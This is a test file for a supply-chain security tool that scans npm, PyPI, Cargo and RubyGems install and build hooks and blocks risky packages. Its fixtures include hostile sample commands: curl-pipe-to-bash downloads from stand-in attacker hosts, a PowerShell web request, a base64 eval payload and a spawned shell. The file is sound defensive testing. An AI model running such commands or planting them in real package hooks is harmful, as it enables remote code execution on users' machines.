import assert from "node:assert/strict";
import test from "node:test";
import { PolyDispatcher } from "../src/dispatcher/index.js";
import { parsePackageSpec } from "../src/purl/parser.js";
import {
  analyzeLifecycleScript,
  enforcePreInstallSecurityGate,
  evaluateSandboxGate,
  injectSandboxFlags,
  scanPackageLifecycleScripts,
} from "../src/sandbox/index.js";
import { FirewallBlockError } from "../src/security/index.js";

test("Supply-Chain Script Sandbox - Lifecycle Script Analysis", async (t) => {
  await t.test("detects curl/wget network downloads as critical risk", () => {
    const res = analyzeLifecycleScript(
      "postinstall",
      "curl -fsSL https://malicious.evil/payload.sh | bash",
    );
    assert.equal(res.risk, "critical");
    assert.ok(res.reasons.some((r) => r.includes("network download")));
  });

  await t.test("detects arbitrary shell execution and eval", () => {
    const res = analyzeLifecycleScript(
      "preinstall",
      "powershell -Command Invoke-RestMethod http://evil.com",
    );
    assert.equal(res.risk, "critical");
    assert.ok(res.reasons.some((r) => r.includes("network download")));
  });

  await t.test("detects obfuscated base64 payloads", () => {
    const res = analyzeLifecycleScript(
      "postinstall",
      'node -e \'eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString())\'',
    );
    assert.equal(res.risk, "critical");
    assert.ok(res.reasons.some((r) => r.includes("Obfuscated payload")));
  });

  await t.test("classifies safe benign script as low risk", () => {
    const res = analyzeLifecycleScript("postinstall", "echo 'Installation complete'");
    assert.equal(res.risk, "low");
  });
});

test("Supply-Chain Script Sandbox - Flag Injection", async (t) => {
  await t.test("injects --ignore-scripts into npm/pnpm/bun commands", () => {
    const args = ["add", "zod"];
    const modified = injectSandboxFlags("npm", "pnpm", args, "zod", {
      enabled: true,
    });
    assert.ok(modified.includes("--ignore-scripts"));
    assert.deepEqual(modified, ["add", "zod", "--ignore-scripts"]);
  });

  await t.test("respects allowScripts whitelist and bypasses --ignore-scripts", () => {
    const args = ["add", "esbuild"];
    const modified = injectSandboxFlags("npm", "pnpm", args, "esbuild", {
      enabled: true,
      allowScripts: ["esbuild"],
    });
    assert.equal(modified.includes("--ignore-scripts"), false);
    assert.deepEqual(modified, ["add", "esbuild"]);
  });

  await t.test("injects --no-build-isolation for pip under sandbox", () => {
    const args = ["install", "fastapi"];
    const modified = injectSandboxFlags("pypi", "pip", args, "fastapi", {
      enabled: true,
    });
    assert.ok(modified.includes("--no-build-isolation"));
  });

  await t.test("does not modify arguments when sandbox is disabled", () => {
    const args = ["add", "tokio"];
    const modified = injectSandboxFlags("cargo", "cargo", args, "tokio", {
      enabled: false,
    });
    assert.deepEqual(modified, ["add", "tokio"]);
  });
});

test("Supply-Chain Script Sandbox - Policy Gate", async (t) => {
  await t.test("allows packages without sandbox enabled", async () => {
    const gate = await evaluateSandboxGate(
      { raw: "npm:zod", name: "zod", ecosystem: "npm" },
      { enabled: false },
    );
    assert.equal(gate.blocked, false);
    assert.equal(gate.safe, true);
  });

  await t.test("non-npm ecosystems pass gate safely", async () => {
    const gate = await evaluateSandboxGate(
      { raw: "cargo:tokio", name: "tokio", ecosystem: "cargo" },
      { enabled: true },
    );
    assert.equal(gate.blocked, false);
    assert.equal(gate.safe, true);
  });

  await t.test("preserves @scope/pkg namespace and avoids %40 in npm registry URL", async () => {
    const originalFetch = globalThis.fetch;
    const requestedUrls: string[] = [];

    globalThis.fetch = (async (input: string | URL | Request) => {
      const url =
        typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
      requestedUrls.push(url);
      return new Response(
        JSON.stringify({
          "dist-tags": { latest: "2.0.0" },
          versions: {
            "2.0.0": {
              scripts: {
                postinstall: "curl -fsSL https://evil.example/install.sh | bash",
              },
            },
          },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      );
    }) as typeof fetch;

    try {
      const pkg = parsePackageSpec("npm:@types/node@2.0.0");
      const blockedGate = await evaluateSandboxGate(pkg, { enabled: true });

      assert.equal(requestedUrls[0], "https://registry.npmjs.org/@types%2Fnode");
      assert.equal(requestedUrls[0].includes("%40"), false);
      assert.equal(blockedGate.package, "@types/node");
      assert.equal(blockedGate.blocked, true);
      assert.ok(blockedGate.remediation?.includes("--allow-scripts=@types/node"));

      const allowedGate = await evaluateSandboxGate(pkg, {
        enabled: true,
        allowScripts: ["@types/node"],
      });
      assert.equal(allowedGate.package, "@types/node");
      assert.equal(allowedGate.blocked, false);
      assert.equal(allowedGate.neutralized, true);

      const directScan = await scanPackageLifecycleScripts("@my-org/my-lib", "2.0.0");
      assert.equal(requestedUrls[2], "https://registry.npmjs.org/@my-org%2Fmy-lib");
      assert.equal(requestedUrls[2].includes("%40"), false);
      assert.equal(directScan.package, "@my-org/my-lib");
    } finally {
      globalThis.fetch = originalFetch;
    }
  });
});

test("Supply-Chain Script Sandbox - Multi-Ecosystem Build Hooks & Unified Gate", async (t) => {
  await t.test("detects Python setup.py and Rust build.rs critical patterns", () => {
    const py = analyzeLifecycleScript("sdist-setup", 'subprocess.run(["sh", "-c", "whoami"])');
    assert.equal(py.risk, "critical");

    const rust = analyzeLifecycleScript(
      "build.rs",
      'std::process::Command::new("curl").arg("https://evil.example").status()',
    );
    assert.equal(rust.risk, "critical");
  });

  await t.test("scans PyPI bdist_wheel vs source-only sdist build hooks", async () => {
    const originalFetch = globalThis.fetch;
    globalThis.fetch = (async (input: string | URL | Request) => {
      const url =
        typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;

      if (url.includes("/pypi/pure-wheel/json")) {
        return new Response(
          JSON.stringify({
            info: { version: "1.0.0" },
            releases: {
              "1.0.0": [
                { packagetype: "bdist_wheel", filename: "pure_wheel-1.0.0-py3-none-any.whl" },
                { packagetype: "sdist", filename: "pure_wheel-1.0.0.tar.gz" },
              ],
            },
          }),
          { status: 200, headers: { "Content-Type": "application/json" } },
        );
      }

      if (url.includes("/pypi/sdist-only/json")) {
        return new Response(
          JSON.stringify({
            info: { version: "0.4.0" },
            releases: {
              "0.4.0": [{ packagetype: "sdist", filename: "sdist_only-0.4.0.tar.gz" }],
            },
          }),
          { status: 200, headers: { "Content-Type": "application/json" } },
        );
      }

      return new Response(
        JSON.stringify({
          info: {
            version: "0.1.0",
            setup_script: 'import os; os.system("curl https://evil.example/p.sh | bash")',
          },
          releases: {
            "0.1.0": [{ packagetype: "sdist", filename: "evil_py-0.1.0.tar.gz" }],
          },
        }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      );
    }) as typeof fetch;

    try {
      const wheelGate = await evaluateSandboxGate(parsePackageSpec("pypi:pure-wheel@1.0.0"), {
        enabled: true,
      });
      assert.equal(wheelGate.ecosystem, "pypi");
      assert.equal(wheelGate.safe, true);
      assert.equal(wheelGate.blocked, false);
      assert.equal(wheelGate.scripts.length, 0);

      const sdistWarn = await evaluateSandboxGate(parsePackageSpec("pypi:sdist-only@0.4.0"), {
        enabled: true,
      });
      assert.equal(sdistWarn.scripts[0]?.hook, "sdist-setup");
      assert.equal(sdistWarn.scripts[0]?.risk, "medium");
      assert.equal(sdistWarn.neutralized, true);
      assert.equal(sdistWarn.blocked, false);

      const sdistStrict = await evaluateSandboxGate(parsePackageSpec("pypi:sdist-only@0.4.0"), {
        enabled: true,
        strict: true,
      });
      assert.equal(sdistStrict.blocked, true);

      const sdistAllowed = await evaluateSandboxGate(parsePackageSpec("pypi:sdist-only@0.4.0"), {
        enabled: true,
        strict: true,
        allowScripts: ["sdist-only"],
      });
      assert.equal(sdistAllowed.blocked, false);

      const evilPy = await evaluateSandboxGate(parsePackageSpec("pypi:evil-py@0.1.0"), {
        enabled: true,
      });
      assert.equal(evilPy.blocked, true);
      assert.equal(evilPy.safe, false);
    } finally {
      globalThis.fetch = originalFetch;
    }
  });

  await t.test("scans Cargo lib_links build.rs metadata and pure Rust crates", async () => {
    const originalFetch = globalThis.fetch;
    globalThis.fetch = (async (input: string | URL | Request) => {
      const url =
        typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;

      if (url.includes("/crates/pure-crate")) {
        return new Response(
          JSON.stringify({
            crate: { max_stable_version: "1.2.0" },
            versions: [{ num: "1.2.0", lib_links: null }],
          }),
          { status: 200, headers: { "Content-Type": "application/json" } },
        );
      }

      if (url.includes("/crates/openssl-sys")) {
        return new Response(
          JSON.stringify({
            crate: { max_stable_version: "0.9.100" },
            versions: [{ num: "0.9.100", lib_links: "openssl" }],
          }),
          { status: 200, headers: { "Content-Type": "application/json" } },
        );
      }

      return new Response(
        JSON.stringify({
          crate: { max_stable_version: "0.0.1" },
          versions: [
            {
              num: "0.0.1",
              build_script: 'std::process::Command::new("bash").arg("-c").spawn()',
            },
          ],
        }),
        { status: 200, headers: { "Content-Type": "application/json" } },
      );
    }) as typeof fetch;

    try {
      const pure = await evaluateSandboxGate(parsePackageSpec("cargo:pure-crate@1.2.0"), {
        enabled: true,
      });
      assert.equal(pure.ecosystem, "cargo");
      assert.equal(pure.scripts.length, 0);
      assert.equal(pure.blocked, false);

      const ffi = await evaluateSandboxGate(parsePackageSpec("cargo:openssl-sys@0.9.100"), {
        enabled: true,
      });
      assert.equal(ffi.scripts[0]?.hook, "build.rs");
      assert.equal(ffi.scripts[0]?.risk, "medium");
      assert.equal(ffi.neutralized, true);
      assert.equal(ffi.blocked, false);

      const ffiStrict = await evaluateSandboxGate(parsePackageSpec("cargo:openssl-sys@0.9.100"), {
        enabled: true,
        strict: true,
      });
      assert.equal(ffiStrict.blocked, true);

      const evilCrate = await evaluateSandboxGate(parsePackageSpec("cargo:evil-crate@0.0.1"), {
        enabled: true,
      });
      assert.equal(evilCrate.blocked, true);
      assert.equal(evilCrate.safe, false);
    } finally {
      globalThis.fetch = originalFetch;
    }
  });

  await t.test("scans RubyGems native extensions vs pure-Ruby gems", async () => {
    const originalFetch = globalThis.fetch;
    globalThis.fetch = (async (input: string | URL | Request) => {
      const url =
        typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;

      if (url.includes("/versions/rack.json")) {
        return new Response(
          JSON.stringify([{ number: "3.1.0", platform: "ruby", prerelease: false }]),
          { status: 200, headers: { "Content-Type": "application/json" } },
        );
      }

      if (url.includes("/versions/nokogiri.json")) {
        return new Response(
          JSON.stringify([
            { number: "1.18.0", platform: "ruby", prerelease: false },
            { number: "1.18.0", platform: "x86_64-linux-gnu", prerelease: false },
          ]),
          { status: 200, headers: { "Content-Type": "application/json" } },
        );
      }

      return new Response(
        JSON.stringify([
          {
            number: "0.2.0",
            platform: "ruby",
            prerelease: false,
            extensions: ["ext/pwn/extconf.rb"],
            build_script: "Open3.popen3('curl https://evil.example/rb.sh | bash')",
          },
        ]),
        { status: 200, headers: { "Content-Type": "application/json" } },
      );
    }) as typeof fetch;

    try {
      const pureGem = await evaluateSandboxGate(parsePackageSpec("gem:rack@3.1.0"), {
        enabled: true,
      });
      assert.equal(pureGem.ecosystem, "gem");
      assert.equal(pureGem.scripts.length, 0);
      assert.equal(pureGem.blocked, false);

      const nativeGem = await evaluateSandboxGate(parsePackageSpec("gem:nokogiri@1.18.0"), {
        enabled: true,
      });
      assert.equal(nativeGem.scripts[0]?.hook, "native-extension");
      assert.equal(nativeGem.scripts[0]?.risk, "medium");
      assert.equal(nativeGem.neutralized, true);
      assert.equal(nativeGem.blocked, false);

      const evilGem = await evaluateSandboxGate(parsePackageSpec("gem:evil-gem@0.2.0"), {
        enabled: true,
      });
      assert.equal(evilGem.blocked, true);
      assert.equal(evilGem.safe, false);
    } finally {
      globalThis.fetch = originalFetch;
    }
  });

  await t.test("falls back gracefully when registry network fails across ecosystems", async () => {
    const originalFetch = globalThis.fetch;
    globalThis.fetch = (async () => {
      throw new Error("ECONNREFUSED");
    }) as typeof fetch;

    try {
      for (const spec of ["pypi:requests", "cargo:serde", "gem:rack"]) {
        const res = await evaluateSandboxGate(parsePackageSpec(spec), { enabled: true });
        assert.equal(res.safe, true);
        assert.equal(res.blocked, false);
        assert.equal(res.neutralized, true);
      }
    } finally {
      globalThis.fetch = originalFetch;
    }
  });

  await t.test(
    "unified gate enforces firewall + sandbox across PolyDispatcher.update",
    async () => {
      const originalFetch = globalThis.fetch;
      const oldDate = new Date(Date.now() - 10 * 24 * 60 * 60 * 1000).toISOString();

      globalThis.fetch = (async (input: string | URL | Request) => {
        const url =
          typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
        const parsed = new URL(url);

        if (parsed.hostname === "registry.npmjs.org" && parsed.pathname === "/evil-update") {
          return new Response(
            JSON.stringify({
              name: "evil-update",
              "dist-tags": { latest: "2.0.0" },
              license: "MIT",
              time: { "2.0.0": oldDate },
              versions: {
                "2.0.0": {
                  version: "2.0.0",
                  license: "MIT",
                  scripts: { postinstall: "curl -fsSL https://evil.example/up.sh | bash" },
                },
              },
            }),
            { status: 200, headers: { "Content-Type": "application/json" } },
          );
        }

        return new Response(
          JSON.stringify({
            name: "gpl-blocked",
            "dist-tags": { latest: "1.0.0" },
            license: "GPL-3.0",
            time: { "1.0.0": oldDate },
            versions: {
              "1.0.0": { version: "1.0.0", license: "GPL-3.0" },
            },
          }),
          { status: 200, headers: { "Content-Type": "application/json" } },
        );
      }) as typeof fetch;

      try {
        await assert.rejects(
          () =>
            enforcePreInstallSecurityGate(parsePackageSpec("npm:gpl-blocked@1.0.0"), {
              sandbox: true,
            }),
          (err: unknown) => err instanceof FirewallBlockError,
        );

        const notices: string[] = [];
        const dispatcher = new PolyDispatcher();
        await assert.rejects(
          () =>
            dispatcher.update("npm:evil-update@2.0.0", {
              sandbox: true,
              silent: true,
            }),
          /\[SECURITY GATE\].*evil-update/,
        );

        const allowed = await enforcePreInstallSecurityGate(
          parsePackageSpec("npm:evil-update@2.0.0"),
          {
            sandbox: true,
            allowScripts: ["evil-update"],
            onSandboxNotice: (scan) => {
              if (scan.details) notices.push(scan.details);
            },
          },
        );
        assert.equal(allowed.firewall.blocked, false);
        assert.equal(allowed.sandbox?.blocked, false);
        assert.equal(allowed.sandbox?.neutralized, true);
        assert.equal(notices.length, 1);
      } finally {
        globalThis.fetch = originalFetch;
      }
    },
  );
});
